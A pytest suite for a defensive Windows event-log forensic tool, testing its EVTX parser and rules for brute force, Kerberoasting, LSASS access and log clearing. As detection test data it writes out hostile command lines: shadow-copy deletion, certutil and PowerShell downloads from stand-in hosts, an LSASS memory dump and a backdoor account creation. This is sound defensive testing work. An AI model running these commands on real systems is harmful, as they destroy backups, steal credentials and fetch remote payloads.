import datetime as dt
import os
from pathlib import Path

import pytest

from defensive_tool import steps
from defensive_tool.cli import main
from defensive_tool.core import evtx
from defensive_tool.core.case import Case
from defensive_tool.core.evidence import verify_citations
from defensive_tool.modules import winevents
from evtx_builder import build_evtx

T0 = dt.datetime(2026, 3, 1, 10, 0, 0)


def ev(event_id, data=None, sec=0, channel="Security", provider="Microsoft-Windows-Security-Auditing", sid=""):
    return {"event_id": event_id, "time": T0 + dt.timedelta(seconds=sec), "channel": channel,
            "provider": provider, "data": data or {}, "sid": sid, "computer": "SRV01"}


def write(tmp_path, events, name="Security.evtx"):
    p = tmp_path / name
    p.write_bytes(build_evtx(events))
    return p


# --- parser ----------------------------------------------------------------------------
def test_parser_reads_templates_names_and_values(tmp_path):
    events = [ev(4625, {"TargetUserName": f"u{i}", "IpAddress": "203.0.113.9"}, sec=i, sid="S-1-5-18") for i in range(3)]
    events.append(ev(1102))
    got = list(evtx.iter_events(write(tmp_path, events)))
    assert [e.record_id for e in got] == [1, 2, 3, 4]
    assert [e.event_id for e in got] == [4625, 4625, 4625, 1102]
    # la seconda e terza istanza usano il template e i nomi gia' definiti (per riferimento)
    assert got[2].data == {"TargetUserName": "u2", "IpAddress": "203.0.113.9"}
    assert got[0].user_sid == "S-1-5-18" and got[0].computer == "SRV01" and got[0].channel == "Security"
    assert got[0].timestamp == "2026-03-01T10:00:00.000000Z"
    assert "<EventID>4625</EventID>" in got[0].xml


def test_parser_handles_many_chunks_and_find_record(tmp_path):
    events = [ev(4624, {"TargetUserName": "alice" * 20, "LogonType": "3", "Note": "x" * 300}, sec=i) for i in range(400)]
    p = write(tmp_path, events)
    st = evtx.EvtxStats()
    got = list(evtx.iter_events(p, st))
    assert len(got) == 400 and st.chunks >= 3 and st.bad_records == 0
    assert evtx.find_record(p, 399).data["LogonType"] == "3"
    assert evtx.find_record(p, 9999) is None
    assert evtx.read_header(p)["chunk_count"] == st.chunks


def test_corrupt_data_is_counted_not_fatal(tmp_path):
    p = write(tmp_path, [ev(4624, {"A": "1"}, sec=i) for i in range(5)])
    raw = bytearray(p.read_bytes())
    # corrompe il contenuto del terzo record (dopo l'intestazione del record) senza toccarne la dimensione
    off = 4096 + 512
    for _ in range(2):
        off += int.from_bytes(raw[off + 4:off + 8], "little")
    raw[off + 24:off + 60] = b"\xff" * 36
    p.write_bytes(bytes(raw))
    st = evtx.EvtxStats()
    got = list(evtx.iter_events(p, st))
    assert st.bad_records == 1 and len(got) == 4


def test_not_an_evtx_file(tmp_path):
    p = tmp_path / "x.evtx"
    p.write_bytes(b"MZ" + b"\0" * 5000)
    with pytest.raises(evtx.EvtxError):
        list(evtx.iter_events(p))
    with pytest.raises(evtx.EvtxError):
        evtx.read_header(p)


def test_truncated_file_does_not_crash(tmp_path):
    p = write(tmp_path, [ev(4624, {"A": "1"}, sec=i) for i in range(20)])
    p.write_bytes(p.read_bytes()[:4096 + 2000])
    list(evtx.iter_events(p))  # nessuna eccezione


SAMPLES = Path(os.environ["DTOOL_EVTX_SAMPLES"]) if os.environ.get("DTOOL_EVTX_SAMPLES") else None


@pytest.mark.skipif(SAMPLES is None or not SAMPLES.is_dir(), reason="DTOOL_EVTX_SAMPLES non impostata (campioni reali)")
def test_real_samples_match_reference_parser():
    reference = pytest.importorskip("Evtx.Evtx")
    import xml.etree.ElementTree as ET

    ns = "{http://schemas.microsoft.com/win/2004/08/events/event}"
    checked = 0
    for path in sorted(SAMPLES.glob("*.evtx")):
        mine = {e.record_id: e for e in evtx.iter_events(path)}
        with reference.Evtx(str(path)) as f:
            for rec in f.records():
                try:
                    root = ET.fromstring(rec.xml())
                except Exception:
                    continue
                system = root.find(f"{ns}System")
                rid = int(system.find(f"{ns}EventRecordID").text)
                if rid not in mine:  # file "malformed": il numero nell'XML non coincide con quello del record
                    continue
                m = mine[rid]
                assert m.event_id == int(system.find(f"{ns}EventID").text or 0)
                assert m.channel == (system.find(f"{ns}Channel").text or "")
                assert m.computer == (system.find(f"{ns}Computer").text or "")
                checked += 1
    assert checked > 1000


# --- regole ----------------------------------------------------------------------------
def titles(findings):
    return [f.title for f in findings]


def analyze(tmp_path, events, **kw):
    return winevents.analyze(write(tmp_path, events), **kw)


def test_bruteforce_then_success_is_critical(tmp_path):
    events = [ev(4625, {"TargetUserName": "admin", "IpAddress": "203.0.113.9", "LogonType": "3"}, sec=i)
              for i in range(12)]
    events.append(ev(4624, {"TargetUserName": "admin", "IpAddress": "203.0.113.9", "LogonType": "3"}, sec=60))
    events.append(ev(4624, {"TargetUserName": "bob", "IpAddress": "93.184.216.34", "LogonType": "10"}, sec=70))
    _, findings = analyze(tmp_path, events)
    brute = next(f for f in findings if "Brute force" in f.title)
    assert brute.severity == "critical" and "seguiti da un accesso riuscito" in brute.title
    assert brute.evidence["count"] == 12 and brute.evidence["ip"] == "203.0.113.9"
    # un accesso RDP da un IP pubblico viene segnalato a parte (203.0.113.0/24 e' un range di documentazione)
    rdp = next(f for f in findings if "IP pubblico" in f.title)
    assert "RDP" in rdp.title and rdp.severity == "high"


def test_password_spraying_and_threshold(tmp_path):
    events = [ev(4625, {"TargetUserName": f"user{i}", "IpAddress": "198.51.100.4"}, sec=i) for i in range(10)]
    _, findings = analyze(tmp_path, events)
    assert any("Password spraying" in t for t in titles(findings))
    _, quiet = analyze(tmp_path, events, bruteforce_threshold=50)
    assert not any("spraying" in t or "Brute" in t for t in titles(quiet))


def test_log_clear_account_group_service_and_task(tmp_path):
    events = [
        ev(1102, {"SubjectUserName": "mallory", "SubjectDomainName": "CORP"}),
        ev(104, {"SubjectUserName": "mallory"}, channel="System", provider="Microsoft-Windows-Eventlog", sec=1),
        ev(4720, {"TargetUserName": "support$$", "SubjectUserName": "mallory"}, sec=2),
        ev(4732, {"TargetUserName": "Administrators", "MemberSid": "S-1-5-21-1-2-3-1001",
                  "SubjectUserName": "mallory"}, sec=3),
        ev(4732, {"TargetUserName": "Users", "MemberSid": "S-1-5-21-1-2-3-1002"}, sec=4),
        ev(7045, {"ServiceName": "updater", "ImagePath": r"C:\Users\Public\up.exe"}, channel="System",
           provider="Service Control Manager", sec=5),
        ev(4698, {"TaskName": r"\Backdoor", "TaskContent": r"<Command>C:\Users\Public\x.exe</Command>"}, sec=6),
        ev(4719, {"SubjectUserName": "mallory"}, sec=7),
    ]
    _, findings = analyze(tmp_path, events)
    by = {f.title: f for f in findings}
    assert by["Registro Security cancellato"].severity == "high"
    assert any("Registro 'System' cancellato" in t for t in by)
    assert "Account creato: support$$" in by
    assert "Membro aggiunto al gruppo privilegiato 'Administrators'" in by
    assert not any("'Users'" in t for t in by)  # gruppi non privilegiati ignorati
    assert by["Nuovo servizio installato: updater"].severity == "high"
    assert by[r"Attivita' pianificata creata: \Backdoor"].severity == "high"
    assert "Criteri di audit modificati" in by


def test_command_line_rules(tmp_path):
    cmds = [
        r"vssadmin.exe delete shadows /all /quiet",
        r"powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAA==",
        r"certutil.exe -urlcache -split -f http://evil.example/a.exe a.exe",
        r"rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump 612 C:\t\l.dmp full",
        r"net user hax P@ssw0rd /add",
        r"notepad.exe C:\notes.txt",
    ]
    events = [ev(4688, {"CommandLine": c, "SubjectUserName": "bob"}, sec=i) for i, c in enumerate(cmds)]
    _, findings = analyze(tmp_path, events)
    t = titles(findings)
    assert any("copie shadow" in x for x in t)
    assert any("comando codificato" in x for x in t)
    assert any("certutil" in x for x in t)
    assert any("Furto di credenziali" in x for x in t)
    assert any("Creazione di utente" in x for x in t)
    assert not any("notepad" in (f.detail or "") for f in findings)
    assert next(f for f in findings if "copie shadow" in f.title).severity == "critical"


def test_powershell_sysmon_defender(tmp_path):
    ps = {"channel": "Microsoft-Windows-PowerShell/Operational", "provider": "Microsoft-Windows-PowerShell"}
    sm = {"channel": "Microsoft-Windows-Sysmon/Operational", "provider": "Microsoft-Windows-Sysmon"}
    wd = {"channel": "Microsoft-Windows-Windows Defender/Operational", "provider": "Microsoft-Windows-Windows Defender"}
    events = [
        {**ev(4104, {"ScriptBlockText": "IEX (New-Object Net.WebClient).DownloadString('http://x.example/p')"}), **ps},
        {**ev(10, {"SourceImage": r"C:\t\x.exe", "TargetImage": r"C:\Windows\system32\lsass.exe",
                   "GrantedAccess": "0x1010"}, sec=1), **sm},
        {**ev(8, {"SourceImage": r"C:\t\a.exe", "TargetImage": r"C:\Windows\explorer.exe"}, sec=2), **sm},
        {**ev(3, {"Image": r"C:\Windows\System32\mshta.exe", "Initiated": "true", "DestinationIp": "93.184.216.34",
                  "DestinationPort": "443"}, sec=3), **sm},
        {**ev(1117, {"Threat Name": "Trojan:Win32/Test", "Path": r"C:\Users\bob\a.exe"}, sec=4), **wd},
        {**ev(5001, {}, sec=5), **wd},
    ]
    _, findings = analyze(tmp_path, events, bruteforce_threshold=10)
    t = titles(findings)
    assert any("download di contenuti" in x for x in t)
    assert any("LSASS" in x for x in t) and any("CreateRemoteThread" in x for x in t)
    assert any("mshta.exe apre una connessione" in x for x in t)
    assert any("Trojan:Win32/Test" in x for x in t) and any("Defender disattivata" in x for x in t)
    assert next(f for f in findings if "LSASS" in f.title).severity == "critical"


def test_kerberoasting(tmp_path):
    events = [ev(4769, {"TargetUserName": "bob@CORP", "ServiceName": f"svc{i}", "TicketEncryptionType": "0x17"}, sec=i)
              for i in range(6)]
    events.append(ev(4769, {"TargetUserName": "bob@CORP", "ServiceName": "krbtgt", "TicketEncryptionType": "0x17"}))
    _, findings = analyze(tmp_path, events)
    k = next(f for f in findings if "Kerberoasting" in f.title)
    assert k.evidence["count"] == 6


def test_benign_activity_has_no_findings(tmp_path):
    events = [ev(4624, {"TargetUserName": "alice", "IpAddress": "10.0.0.5", "LogonType": "3"}, sec=i) for i in range(30)]
    events.append(ev(4672, {"SubjectUserName": "SYSTEM"}))
    events.append(ev(4688, {"CommandLine": r"C:\Windows\system32\notepad.exe", "SubjectUserName": "alice"}))
    data, findings = analyze(tmp_path, events)
    assert findings == [] and data["records"] == 32 and data["bad_records"] == 0


# --- citazioni, passo, CLI -----------------------------------------------------------
def _attack_file(tmp_path):
    events = [ev(4625, {"TargetUserName": "admin", "IpAddress": "203.0.113.9"}, sec=i) for i in range(11)]
    events.append(ev(1102, {"SubjectUserName": "mallory"}, sec=30))
    return write(tmp_path, events)


def test_evtx_citations_are_verified_and_tampering_detected(tmp_path):
    src = _attack_file(tmp_path)
    case = Case(tmp_path / "caso", name="t", analyst="a")
    steps.run_evtx(case, lambda m, d, f: case.save_artifact(m, d, f), src, engine="native")
    res = verify_citations(case)
    assert res["checked"] >= 2 and res["verified"] == res["checked"]
    # stesso numero di record ma ID evento diverso: la citazione non regge piu'
    other = [ev(4624, {"TargetUserName": "x"}, sec=i) for i in range(12)]
    src.write_bytes(build_evtx(other))
    res = verify_citations(case)
    assert res["mismatched"]
    src.unlink()
    res = verify_citations(case)
    assert res["unverifiable"] and not res["mismatched"]


def test_native_step_registers_inputs_and_walks_directories(tmp_path):
    logs = tmp_path / "logs"
    logs.mkdir()
    _attack_file(logs)
    case = Case(tmp_path / "caso", name="t", analyst="a")
    steps.run_evtx(case, lambda m, d, f: case.save_artifact(m, d, f), logs)
    hashes = case.custody_hashes()
    assert any(k.endswith("Security.evtx") for k in hashes)
    with pytest.raises(FileNotFoundError):
        steps.run_evtx(case, lambda *a: None, tmp_path / "vuota_inesistente")


def test_cli_evtx_default_engine_is_native(tmp_path, capsys):
    src = _attack_file(tmp_path)
    case_dir = tmp_path / "caso"
    assert main(["evtx", str(src), "--case", str(case_dir)]) == 0
    assert main(["verify", "--case", str(case_dir)]) == 0
    assert main(["report", "--case", str(case_dir)]) == 0
    html = next((case_dir / "reports").glob("*.html")).read_text(encoding="utf-8")
    assert "Registro Security cancellato" in html
